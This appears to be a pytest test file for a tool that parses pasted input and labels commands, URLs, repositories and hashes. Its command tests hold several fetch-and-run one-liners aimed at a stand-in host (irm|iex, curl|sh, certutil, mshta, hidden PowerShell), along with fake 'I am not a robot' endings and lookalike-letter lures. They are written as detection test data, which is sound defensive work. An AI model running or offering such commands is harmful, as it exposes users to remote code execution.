import pytest

from whatwillrun.target import parse

HASH = "a" * 64


@pytest.mark.parametrize(
    ("text", "kind", "value"),
    [
        ("https://a.example/install.ps1", "url", "https://a.example/install.ps1"),
        ("a.example/install.ps1", "url", "https://a.example/install.ps1"),
        ("https://github.com/owner/repo", "repository", "owner/repo"),
        ("https://github.com/owner/repo.git", "repository", "owner/repo"),
        ("https://www.github.com/owner/repo/?tab=readme", "repository", "owner/repo"),
        ("https://github.com/owner/repo/tree/main", "repository", "owner/repo"),
        ("https://github.com/owner/repo/releases/tag/v1", "repository", "owner/repo"),
        ("git@github.com:owner/repo.git", "repository", "owner/repo"),
        ("owner/repo", "repository", "owner/repo"),
        (
            "https://github.com/o/r/releases/download/v1/x.exe",
            "url",
            "https://github.com/o/r/releases/download/v1/x.exe",
        ),
        ("https://github.com/o/r/blob/main/a.sh", "url", "https://raw.githubusercontent.com/o/r/main/a.sh"),
        (HASH, "hash", HASH),
        (HASH.upper(), "hash", HASH),
        ("d41d8cd98f00b204e9800998ecf8427e", "hash", "d41d8cd98f00b204e9800998ecf8427e"),
    ],
)
def test_what_is_being_asked(text, kind, value):
    target = parse(text)
    assert (target.kind, target.value) == (kind, value)


@pytest.mark.parametrize(
    ("text", "language", "value"),
    [
        ("irm https://a.example/x.ps1 | iex", "powershell", "irm https://a.example/x.ps1 | iex"),
        ("PS C:\\Users\\me> irm https://a.example/x | iex", "powershell", "irm https://a.example/x | iex"),
        ("$ curl https://a.example/x | sh", "shell", "curl https://a.example/x | sh"),
        ("curl -fsSL https://a.example/x | bash", "shell", "curl -fsSL https://a.example/x | bash"),
        ("C:\\> certutil -urlcache -f https://a.example/x x.exe", "batch",
         "certutil -urlcache -f https://a.example/x x.exe"),
        ('powershell -w hidden -c "iex (irm https://a.example/x)"', "batch",
         'powershell -w hidden -c "iex (irm https://a.example/x)"'),
        ("powershell -c 'irm https://a.example/x | iex'", "powershell",
         "powershell -c 'irm https://a.example/x | iex'"),
        ("mshta https://a.example/x", "batch", "mshta https://a.example/x"),
        ("npm install -g x", "shell", "npm install -g x"),
        ("winget install x", "shell", "winget install x"),
        ("sudo sh -c \"$(curl https://a.example/x)\"", "shell", "sudo sh -c \"$(curl https://a.example/x)\""),
        ("$ curl a.example/x \\\n>   | sh", "shell", "curl a.example/x \\\n  | sh"),
        ("/bin/bash -c \"$(curl -fsSL https://a.example/x)\"", "shell",
         "/bin/bash -c \"$(curl -fsSL https://a.example/x)\""),
    ],
)  # fmt: skip
def test_a_pasted_command(text, language, value):
    target = parse(text)
    assert (target.kind, target.language, target.value) == ("command", language, value)


def test_a_file_of_the_computer(tmp_path):
    path = tmp_path / "setup.exe"
    path.write_bytes(b"MZ")
    assert parse(str(path)).kind == "file"
    assert parse(f'"{path}"').kind == "file"


def test_a_language_can_be_imposed():
    assert parse("curl x", language="batch").language == "batch"


def test_strange_characters_are_noted():
    target = parse("іrm https://a.example/x | iex")  # the first letter is Cyrillic
    assert target.value.startswith("irm")
    assert [note.rule for note in target.notes] == ["lookalike_letters"]


def test_a_long_line_that_hides_its_end():
    target = parse('powershell -c "iex(irm https://a.example/x)"' + " " * 200 + "# I am not a robot")
    assert target.kind == "command"
    assert [note.rule for note in target.notes] == ["padding", "fake_check"]


@pytest.mark.parametrize(
    "ending",
    [
        "# ✅ I am not a robot - reCAPTCHA Verification ID: 1234",
        "# Cloudflare verification",
        "REM human check",
    ],
)
def test_a_command_that_ends_with_a_false_message(ending):
    assert "fake_check" in [note.rule for note in parse(f"mshta https://a.example/x {ending}").notes]


def test_an_ordinary_comment_is_ordinary():
    assert parse("curl https://a.example/x | sh  # installs x").notes == []
